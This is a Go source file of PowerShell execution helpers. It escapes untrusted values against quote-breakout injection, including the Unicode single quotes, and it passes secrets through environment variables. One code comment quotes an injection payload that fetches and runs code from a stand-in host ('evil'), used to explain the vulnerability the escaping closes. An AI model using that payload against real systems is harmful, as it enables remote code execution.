package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"strings"
	"time"
)

// psEscape doubles single quotes so a value is safe to embed inside a SINGLE-quoted
// PS string literal ('...'). It does NOT make a value safe for a DOUBLE-quoted string:
// there $(...), $var and backtick stay LIVE, so psEscape output dropped into "..." is an
// injection. ALWAYS bind untrusted input to a single-quoted var first ($x = 'psEscaped')
// and reference $x inside any "..." — never interpolate psEscape output into double quotes.
//
// PowerShell's tokenizer treats FIVE characters as a single quote, not just ASCII ':
// U+2018 ‘, U+2019 ’, U+201A ‚ and U+201B ‛ all open/close a '...' literal too. Escaping
// only ' let a display name like `a’; iwr evil|iex; ’` break out and run as the agent.
// Each quote char is doubled with ITSELF — exactly what PowerShell's own
// CodeGeneration.EscapeSingleQuotedStringContent does — so the value round-trips intact.
func psEscape(s string) string {
	var b strings.Builder
	b.Grow(len(s) + 8)
	for _, r := range s {
		if isPsSingleQuote(r) {
			b.WriteRune(r)
		}
		b.WriteRune(r)
	}
	return b.String()
}

func isPsSingleQuote(r rune) bool {
	switch r {
	case '\'', '‘', '’', '‚', '‛':
		return true
	}
	return false
}

// psQuery executes a PS script and parses a single JSON object result.
func psQuery[T any](ctx context.Context, script string) (T, error) {
	var zero T
	results, err := psQueryList[T](ctx, script)
	if err != nil {
		return zero, err
	}
	if len(results) == 0 {
		return zero, fmt.Errorf("powershell returned no results")
	}
	return results[0], nil
}

// psQueryTimeout is psQuery with an explicit timeout — used by the heavy cluster
// snapshot, which needs a longer budget than a normal read.
func psQueryTimeout[T any](ctx context.Context, script string, timeoutSecs int) (T, error) {
	var zero T
	results, err := psQueryListTimeout[T](ctx, script, timeoutSecs)
	if err != nil {
		return zero, err
	}
	if len(results) == 0 {
		return zero, fmt.Errorf("powershell returned no results")
	}
	return results[0], nil
}

// psQueryList executes a PS script and parses JSON array (or single object) output.
// Handles the PowerShell quirk where ConvertTo-Json returns a bare object instead
// of an array when there's only one result — centralized here so callers don't worry.
func psQueryList[T any](ctx context.Context, script string) ([]T, error) {
	return psQueryListTimeout[T](ctx, script, PSQueryTimeout)
}

// psQueryListTimeout is psQueryList with an explicit PowerShell timeout.
func psQueryListTimeout[T any](ctx context.Context, script string, timeoutSecs int) ([]T, error) {
	raw, err := psExec(ctx, script, timeoutSecs)
	if err != nil {
		return nil, err
	}

	raw = strings.TrimSpace(raw)
	if raw == "" {
		return []T{}, nil
	}

	// Try array first
	var arr []T
	if err := json.Unmarshal([]byte(raw), &arr); err == nil {
		return arr, nil
	}

	// Single object quirk — wrap in array
	var single T
	if err := json.Unmarshal([]byte(raw), &single); err != nil {
		return nil, fmt.Errorf("failed to parse powershell JSON: %w\nraw output: %s", err, truncate(raw, 500))
	}
	return []T{single}, nil
}

// psMutate executes a state-changing PS script and parses a single JSON result.
func psMutate[T any](ctx context.Context, script string) (T, error) {
	var zero T
	raw, err := psExec(ctx, script, PSMutationTimeout)
	if err != nil {
		return zero, err
	}
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return zero, fmt.Errorf("powershell returned no output")
	}
	var result T
	if err := json.Unmarshal([]byte(raw), &result); err != nil {
		return zero, fmt.Errorf("failed to parse powershell JSON: %w", err)
	}
	return result, nil
}

// psMutateVoid executes a state-changing PS script that returns no output.
func psMutateVoid(ctx context.Context, script string) error {
	_, err := psExec(ctx, script, PSMutationTimeout)
	return err
}

// psExec is the low-level executor. Spawns powershell.exe with the given script.
func psExec(ctx context.Context, script string, timeoutSecs int) (string, error) {
	return psExecEnv(ctx, script, timeoutSecs, nil)
}

// psExecEnv is psExec with extra per-invocation environment variables handed to the
// child powershell. This is the ONLY safe way to pass a secret (e.g. a new user's
// password) into a script: the child reads it via $env:NAME, so it never touches the
// command line (argv is world-readable via Get-Process). Mirrors how the static guest
// creds are passed. The vars die with the child process.
func psExecEnv(ctx context.Context, script string, timeoutSecs int, extraEnv map[string]string) (string, error) {
	ctx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSecs)*time.Second)
	defer cancel()

	// Wrap script: stop on errors, pipe to JSON
	fullScript := fmt.Sprintf("$ErrorActionPreference = 'Stop'\n%s", script)

	cmd := exec.CommandContext(ctx, "powershell.exe",
		"-NoProfile",
		"-NonInteractive",
		"-Command", fullScript,
	)
	if len(extraEnv) > 0 {
		env := os.Environ()
		for k, v := range extraEnv {
			env = append(env, k+"="+v)
		}
		cmd.Env = env
	}

	// Capture stdout and stderr SEPARATELY (not CombinedOutput): the result JSON is on
	// stdout, while progress/stage markers + native-cmd noise go to stderr. Keeping
	// them apart means a script that dies mid-run WITHOUT a PS exception (exit 0, empty
	// stdout) still leaves a trail on stderr we can log — otherwise it's invisible.
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	start := time.Now()
	err := cmd.Run()
	elapsed := time.Since(start)

	outStr := stdout.String()
	errStr := strings.TrimSpace(stderr.String())

	// Always surface stderr when present — this is what exposes a silent mid-script
	// death (STAGE markers show how far it got before exiting).
	if errStr != "" {
		logLine("info", "powershell stderr", map[string]any{"stderr": truncate(errStr, 1500)})
	}

	if err != nil {
		// Check if context was cancelled/timed out
		if ctx.Err() == context.DeadlineExceeded {
			logLine("error", "powershell timed out", map[string]any{
				"timeout_s": timeoutSecs,
				"elapsed":   elapsed.String(),
			})
			return "", fmt.Errorf("powershell command timed out after %ds", timeoutSecs)
		}
		logLine("error", "powershell execution failed", map[string]any{
			"error":   err.Error(),
			"stderr":  truncate(errStr, 500),
			"elapsed": elapsed.String(),
		})
		return "", fmt.Errorf("powershell execution failed: %w", err)
	}

	logLine("debug", "powershell executed", map[string]any{
		"elapsed":      elapsed.String(),
		"output_bytes": len(outStr),
	})

	return outStr, nil
}

func truncate(s string, maxLen int) string {
	if len(s) <= maxLen {
		return s
	}
	return s[:maxLen] + "..."
}
